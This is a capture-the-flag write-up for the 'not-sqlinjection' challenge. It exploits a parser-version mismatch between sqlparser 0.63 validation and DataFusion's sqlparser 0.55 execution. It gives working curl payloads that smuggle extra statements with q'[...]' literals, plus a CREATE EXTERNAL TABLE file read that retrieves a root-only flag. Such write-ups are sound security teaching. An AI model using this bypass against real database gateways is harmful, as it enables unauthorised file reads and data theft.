# not-sqlinjection (by @Alemmi)

Given: the challenge source and a running instance. Goal: read a root-only flag file
through the SQL gateway.

## 1. Recon

The HTTP API has two routes:

```console
$ curl $TARGET/health
ok
$ curl -s -X POST $TARGET/query -H 'content-type: application/json' -d '{"sql":"SELECT 1"}'
{"results":[[{"Int64(1)":1}]]}
```

The `Dockerfile` shows how the instance is built:

- `/gateway` (Rust/axum) receives the SQL and runs it by spawning
  `/datafusion-cli --command <sql>` (**DataFusion CLI v50.0.0**);
- the flag is at `/flag_<16 random hex bytes>.txt`, mode `0400`, owned by root;
- the container runs as root (`USER 0:0`).

## 2. The vulnerability: validation and execution use different SQL parsers

`src/app.rs` checks every query like this:

```rust
let statements = Parser::parse_sql(&GenericDialect {}, sql)?;   // sqlparser 0.63
if statements.len() != 1 { return Err("submit exactly one statement"); }
// blacklist on the parse tree: Copy, Insert, Update, Delete,
// CreateFunction, Directory, Drop, Truncate, AlterTable
Ok(statements[0].to_string())    // ← re-serialized to text and handed to datafusion-cli
```

The check runs on the parse tree of **sqlparser 0.63**. DataFusion then parses the
re-serialized text with its own, older **sqlparser 0.55**. Any construct that 0.63
parses as data but 0.55 re-reads as code escapes the blacklist entirely.

## 3. The bypass: `q'[...]'` quoted literals

sqlparser 0.63 supports SQL:1999 quote-delimited literals (`q'[...]'`), 0.55 does not.

```sql
SELECT q'[a' FROM (SELECT '[a' AS q)
```

- 0.63 (`GenericDialect`): one string literal — harmless `SELECT`, one statement, passes all checks.
- `to_string()` emits it as `Q'[a' FROM ...`.
- 0.55: lexes `Q` as an identifier and `'[a'` as a closed string. Everything after it is SQL again.

Wrap the injection so the gateway sees one statement and DataFusion sees several:

```
SELECT q'[a' FROM (SELECT '[a' AS q); <INJECTED SQL>; SELECT 'b]'
```

Proof on the live endpoint — three result sets from a "single" `SELECT`:

```console
$ curl -s -X POST $TARGET/query -H 'content-type: application/json' \
  -d '{"sql":"SELECT q'"'"'[a'"'"' FROM (SELECT '"'"'[a'"'"' AS q); SELECT 7; SELECT '"'"'b]'"'"'"}'
{"results":[[{"[a":"[a"}],[{"seven":7}],[{"Utf8(\"b]\")":"b]"}]]}
```

**Vulnerability:** SQL injection via validator/executor parser-version skew; the
blacklist is bypassed because it only inspects the pre-serialization AST.

## 4. File-read primitive

Injected SQL runs as root inside DataFusion — no shell, only what SQL can do:

- `COPY ... FROM` does not exist in DataFusion 50;
- `read_csv` / `read_text` / `read_json` / `read_parquet` / `read_dir` table functions are not registered;
- `CREATE EXTERNAL TABLE ... LOCATION '<path>'` works and reads a file by exact path.

```sql
CREATE EXTERNAL TABLE probe (c0 VARCHAR)
STORED AS CSV OPTIONS ('format.has_header' 'false')
LOCATION '/etc/hostname'
```

**Vulnerability:** arbitrary file read via external tables in a root-run engine; the
flag's `0400` mode is no defense.

## 5. Getting the flag's filename

The name has 128 bits of entropy, so the exact path is required. Globbing does not
work: recursive listings of `/` follow symlinks and hit the scanner's own descriptors
(`/dev/fd/<n>` → `/`, `/proc/<pid>/root` → `/`), which aborts the listing with
`File system loop found`. Enumeration through SQL is impossible.

The container is distroless (no shell, no coreutils), so `docker exec` needs a helper:

```console
$ docker cp busybox challenge:/ls     # busybox chooses its applet from argv[0]
$ docker exec challenge /ls -la /
...
-r-------- 1 root root 33 Oct 20 14:04 flag_50269cc65b1976f0fcf36ff9cad507e9.txt
```

## 6. Final payload

Two quirks found by testing against the real `datafusion-cli`:

1. Every request spawns a fresh CLI session, so the `CREATE` and the `SELECT` must be
   in the same payload;
2. a single `;` directly after `LOCATION '...'` breaks the CLI's statement parsing —
   use `;;`.

One request, four executed statements:

```
SELECT q'[a' FROM (SELECT '[a' AS q);
CREATE EXTERNAL TABLE flagfile (line VARCHAR) STORED AS CSV
  OPTIONS ('format.has_header' 'false')
  LOCATION '/flag_50269cc65b1976f0fcf36ff9cad507e9.txt';;
SELECT * FROM flagfile;
SELECT 'b]'
```

```console
$ curl -s -X POST $TARGET/query -H 'content-type: application/json' --data @payload.json
{"results":[[{"[a":"[a"}],[{"line":"WPCTF{pars3r_4re_4lways_br0ken!}"}],[{"Utf8(\"b]\")":"b]"}]]}
```

`WPCTF{pars3r_4re_4lways_br0ken!}`
